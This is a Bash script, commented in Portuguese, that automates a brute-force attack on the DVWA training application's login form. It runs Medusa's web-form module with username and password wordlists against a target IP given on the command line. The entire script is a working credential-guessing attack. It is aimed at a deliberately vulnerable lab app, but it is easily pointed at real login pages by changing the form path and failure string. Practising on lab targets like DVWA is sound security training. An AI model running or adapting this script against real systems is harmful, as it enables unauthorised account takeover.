#!/usr/bin/env bash
#
# Automação de tentativas de login no formulário do DVWA com Medusa.
# Uso: ./ataque_dvwa_medusa.sh <IP_ALVO>
#
# Pré-requisitos:
#   - DVWA acessível em http://<IP_ALVO>/dvwa/login.php
#   - Nível de segurança do DVWA configurado como "low"
#     (níveis mais altos usam token CSRF, exigindo adaptação deste script)

set -euo pipefail

ALVO="${1:?Informe o IP do alvo. Uso: $0 <IP_ALVO>}"
USUARIOS="$(dirname "$0")/../wordlists/usuarios.txt"
SENHAS="$(dirname "$0")/../wordlists/senhas.txt"

echo "== Automação de login no DVWA em $ALVO =="
medusa -h "$ALVO" -U "$USUARIOS" -P "$SENHAS" \
  -M web-form \
  -m FORM:"/dvwa/login.php:username=^USER^&password=^PASS^&Login=Login:Login failed" \
  -t 4 -f -v 6
